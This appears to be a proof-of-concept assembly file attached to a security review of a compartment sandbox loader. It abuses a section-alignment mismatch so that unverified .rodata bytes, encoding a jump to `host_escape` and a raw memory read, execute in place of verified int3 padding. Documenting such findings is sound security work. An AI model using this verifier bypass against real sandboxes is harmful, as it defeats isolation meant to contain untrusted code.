# Review 4 (2026-12-06), critical: shown running host code against test/host.c.
# .text alignment 2^17 moves .text to BASE+0x20000 while __compart_image_start
# stays at BASE+0x10000. objcopy -O binary starts at .text, the loader reads
# image.bin at BASE+0x10000, so every byte lands 0x10000 lower than verified:
# the last 0x10000 bytes of the RX text mapping hold unverified .rodata.
.intel_syntax noprefix
.text
.p2align 17
.globl work, peek, poke, fill, smash_return, call_ptr
A0:
poke:
fill:
smash_return:
call_ptr:
	xor eax, eax
	jmp compart_gate
.p2align 5
	.fill 0x1000 - 32, 1, 0xcc
work:                         # verified as int3; loaded with .rodata+0
	.fill 0x8000, 1, 0xcc
peek:                         # verified as int3; loaded with .rodata+0x8000
	.fill 0x8000, 1, 0xcc
.section .rodata
	.byte 0x48, 0xb8              # movabs rax, host_escape
	.quad 0x402160
	.byte 0xff, 0xe0              # jmp rax
	.fill 0x8000 - 12, 1, 0
	.byte 0x48, 0x8b, 0x07        # mov rax, [rdi]
	.byte 0xc3                    # ret (to the exit gate the host pushed)
